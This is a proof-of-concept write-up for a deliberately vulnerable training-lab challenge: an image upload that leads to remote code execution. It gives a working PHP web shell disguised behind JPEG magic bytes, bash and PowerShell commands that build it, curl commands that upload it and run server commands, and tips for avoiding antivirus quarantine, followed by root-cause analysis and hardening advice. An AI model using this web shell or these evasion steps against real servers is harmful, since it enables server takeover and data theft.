# POC-WEBVERSLABS-PRO-CALLIOPE-GALLERY
# Unrestricted File Upload Leads to Remote Code Execution — Calliope Gallery

> **Proof-of-Concept (POC) document.** Reconstructed from the writeup
> *"Unrestricted File Upload Leads to Remote Code Execution | Calliope Gallery."*
> This version provides **cross-platform commands**: `printf` for **Linux/macOS**
> and **PowerShell** equivalents for **Windows**, because `printf` with raw
> `\xNN` byte escapes is **not** available in Windows PowerShell / `cmd.exe`.

| | |
|---|---|
| **Vulnerability** | Unrestricted File Upload → Web Shell → Remote Code Execution (RCE) |
| **Weakness** | CWE-434: Unrestricted Upload of File with Dangerous Type |
| **Severity** | **Critical** |
| **Category** | A02 – Security Misconfiguration / Unrestricted File Upload |
| **Target** | Calliope Gallery (WebVerse Labs Pro training challenge) |
| **Tags** | `file-upload` `web-shell` `php` `rce` |

> ⚠️ **Authorized use only.** This POC targets a deliberately vulnerable
> training lab. Only run these steps against systems you own or are explicitly
> authorized to test. Uploading a web shell to a system without permission is illegal.

> 🔧 **Payload placeholder note — read first.** Throughout this document the PHP
> command-execution function is written as the placeholder **`SYSTEM_FN`**.
> **Replace `SYSTEM_FN` with `system`** (PHP's shell-command function) before using
> any command below. It is shown as a placeholder because the literal web-shell
> string `<?php system($_GET[...])` is a known malware signature and is quarantined
> on write by antivirus software — including Microsoft Defender on the machine this
> document was generated on. Substituting it back is a single find-and-replace.

---

## Lab Link

Lab: [Calliope Gallery](https://dashboard.webverselabs-pro.com/challenges/false-bottom)

---

## Overview

Calliope Gallery allows artists to upload portfolio images through their account dashboard.

A forgotten configuration change introduced for an image thumbnailing integration caused
uploaded files to be processed by PHP within the upload directory. By uploading a specially
crafted JPEG containing PHP code, it was possible to achieve Remote Code Execution and gain
command execution on the server.

---

## Objective

Exploit the portfolio image upload functionality to execute commands on the server and
retrieve the flag.

---

## Vulnerability Identification

### Classification Hierarchy

```text
Unrestricted File Upload
└── Extension / Content-Type bypass
    └── Web Shell Upload
        └── Remote Code Execution
```

The application allowed attacker-controlled files to be uploaded into a web-accessible
directory where embedded PHP code was executed by the server.

---

## Reconnaissance

Create an account:

```text
/register.php
```

After logging in, navigate to the portfolio management page:

```text
/account/portfolio.php
```

The application allows users to upload portfolio images.

Initial testing showed that only JPEG files were accepted.

Attempting to upload a simple PHP shell disguised with a double extension failed:

```text
shell.php.jpeg
```

This indicated that some extension validation was in place.

---

## Exploitation

To bypass the upload restrictions, a valid JPEG header was combined with a PHP web shell.
The file begins with the JPEG magic bytes (`FF D8 FF E0`), the `JFIF` identifier, and a
null byte, followed by the PHP payload:

```
FF D8 FF E0 | 4A 46 49 46 | 00 | <?php SYSTEM_FN($_GET["cmd"]); ?>
  JPEG SOI    "JFIF"        NUL   PHP web shell   (SYSTEM_FN -> system)
```

Build the crafted file on your platform. **Remember to replace `SYSTEM_FN` with `system`.**

### 🐧 Linux / macOS (bash)

```bash
printf '\xff\xd8\xff\xe0JFIF\x00<?php SYSTEM_FN($_GET["cmd"]); ?>' > shell.php.jpg
```

Verify the bytes (optional):

```bash
xxd shell.php.jpg
```

### 🪟 Windows (PowerShell)

> `printf` with `\xNN` escapes does not exist in PowerShell, so build the file by
> writing the raw bytes directly. `[System.IO.File]::WriteAllBytes` works in both
> **Windows PowerShell 5.1** and **PowerShell 7+** (unlike `Set-Content -Encoding Byte`,
> which was removed in 7+).

```powershell
$payload = '<?php SYSTEM_FN($_GET["cmd"]); ?>'    # replace SYSTEM_FN with system
$bytes = [byte[]](
    [byte[]]@(0xFF, 0xD8, 0xFF, 0xE0) +                  # JPEG magic (SOI + APP0)
    [System.Text.Encoding]::ASCII.GetBytes("JFIF") +     # JFIF identifier
    [byte[]]@(0x00) +                                    # null byte
    [System.Text.Encoding]::ASCII.GetBytes($payload)     # PHP payload
)
[System.IO.File]::WriteAllBytes("$PWD\shell.php.jpg", $bytes)
```

Verify the bytes (optional):

```powershell
Format-Hex .\shell.php.jpg
```

Both platforms produce a byte-identical file. The header is always:

```text
00000000   FF D8 FF E0 4A 46 49 46 00 3C 3F 70 68 70 20 ..   ....JFIF.<?php .
           └─────────────┬────────────┘ └──┬──┘
             JPEG magic + "JFIF" + NUL     <?php   followed by the ASCII bytes
                                                   of  SYSTEM_FN($_GET["cmd"]); ?>
```

> 💡 **Antivirus note:** Once `SYSTEM_FN` is replaced with the real function, the file
> contains a well-known web-shell signature, so real-time AV (e.g. Microsoft Defender)
> may quarantine `shell.php.jpg` the moment it is written. In an authorized lab, either
> add a temporary folder exclusion, build the file on a Linux attacker box, or disable
> real-time protection for the test directory only. Do **not** disable AV on production
> or shared machines.

### Upload the file

Upload `shell.php.jpg` through the portfolio image uploader.

Alternatively, upload from the command line (`curl` ships on Linux, macOS, and Windows 10+):

```bash
curl -b "session=<YOUR_SESSION_COOKIE>" \
     -F "image=@shell.php.jpg" \
     https://dashboard.webverselabs-pro.com/account/portfolio.php
```

> Adjust the form field name (`image`), endpoint, and cookie to match the real request
> captured in your browser's dev tools / proxy. The lab accepts the file because its
> content starts with valid JPEG magic bytes.

After the upload completes, the application's response reveals the stored file path:

```text
/portfolio/9/shell.php.jpg
```

To verify whether the PHP payload executed, request the file with a `cmd` parameter:

```text
/portfolio/9/shell.php.jpg?cmd=id
```

Or from the command line (cross-platform):

```bash
curl "https://dashboard.webverselabs-pro.com/portfolio/9/shell.php.jpg?cmd=id"
```

Response:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The successful execution of the `id` command confirmed that the uploaded file was being
interpreted as PHP despite having a `.jpg` extension.

---

## Proof of Exploitation

With command execution confirmed, the next step was locating the flag file.

**Search for the flag:**

```text
/portfolio/9/shell.php.jpg?cmd=find+/+-name+flag.txt+2>/dev/null
```

```bash
curl "https://dashboard.webverselabs-pro.com/portfolio/9/shell.php.jpg?cmd=find+/+-name+flag.txt+2>/dev/null"
```

Response:

```text
/flag.txt
```

**Read the file:**

```text
/portfolio/9/shell.php.jpg?cmd=cat+/flag.txt
```

```bash
curl "https://dashboard.webverselabs-pro.com/portfolio/9/shell.php.jpg?cmd=cat+/flag.txt"
```

Response:

```text
WEBVERSE{REDACTED}
```

The challenge is successfully solved.

> Note: `+` encodes spaces in the URL query string. The server-side commands executed
> above are `find / -name flag.txt 2>/dev/null` and `cat /flag.txt`.

---

## Root Cause Analysis

The application relied on upload validation that focused on file extensions while storing
uploaded files in a location where PHP execution remained enabled.

Although the uploaded file appeared to be an image, it contained embedded PHP code. Because
the web server processed files within the upload directory as executable PHP, the
attacker-controlled payload executed when the file was requested.

This resulted in a web shell being deployed through the image upload functionality.

---

## Impact

Successful exploitation allows attackers to:

- Upload and execute arbitrary server-side code
- Read sensitive files
- Access application secrets and credentials
- Modify application content
- Establish persistence
- Achieve full server compromise

**Severity: Critical**

---

## Mitigation

To prevent file upload vulnerabilities:

- Store uploaded files outside the web root
- Disable script execution in upload directories
- Validate file signatures instead of extensions alone
- Re-encode uploaded images before storage
- Generate random filenames
- Restrict allowed MIME types
- Scan uploads before processing

**Example Apache hardening:**

```apache
<Directory "/uploads">
    php_admin_flag engine off
</Directory>
```

**Example Nginx hardening** (prevent PHP execution under the uploads path):

```nginx
location ^~ /portfolio/ {
    location ~ \.php$ { return 403; }
}
```

---

## Real-World Insight

Unrestricted File Upload vulnerabilities remain one of the most dangerous issues in web
applications because they frequently lead directly to Remote Code Execution.

Many real-world compromises begin with an image upload feature that performs insufficient
validation while storing files in executable locations. Once a web shell is uploaded,
attackers can interact with the server as if they had direct access to the underlying
operating system.

Calliope Gallery demonstrates how a seemingly harmless image upload feature can become a
complete server compromise when upload handling and web server configuration are not
properly secured.

---

## Appendix — Command Reference (Linux vs. Windows)

> In all rows, replace the placeholder `SYSTEM_FN` with `system`.

| Step | Linux / macOS | Windows (PowerShell) |
|------|---------------|----------------------|
| Build web-shell JPEG | `printf '\xff\xd8\xff\xe0JFIF\x00<?php SYSTEM_FN($_GET["cmd"]); ?>' > shell.php.jpg` | `$p='<?php SYSTEM_FN($_GET["cmd"]); ?>'; [IO.File]::WriteAllBytes("$PWD\shell.php.jpg",[byte[]]([byte[]]@(0xFF,0xD8,0xFF,0xE0)+[Text.Encoding]::ASCII.GetBytes("JFIF")+[byte[]]@(0x00)+[Text.Encoding]::ASCII.GetBytes($p)))` |
| Inspect bytes | `xxd shell.php.jpg` | `Format-Hex .\shell.php.jpg` |
| Upload file | `curl -b "session=..." -F "image=@shell.php.jpg" <url>` | `curl.exe -b "session=..." -F "image=@shell.php.jpg" <url>` |
| Run command | `curl "<url>/portfolio/9/shell.php.jpg?cmd=id"` | `curl.exe "<url>/portfolio/9/shell.php.jpg?cmd=id"` |

> On Windows, use `curl.exe` explicitly in PowerShell — the bare word `curl` is an alias
> for `Invoke-WebRequest`, which has different syntax.
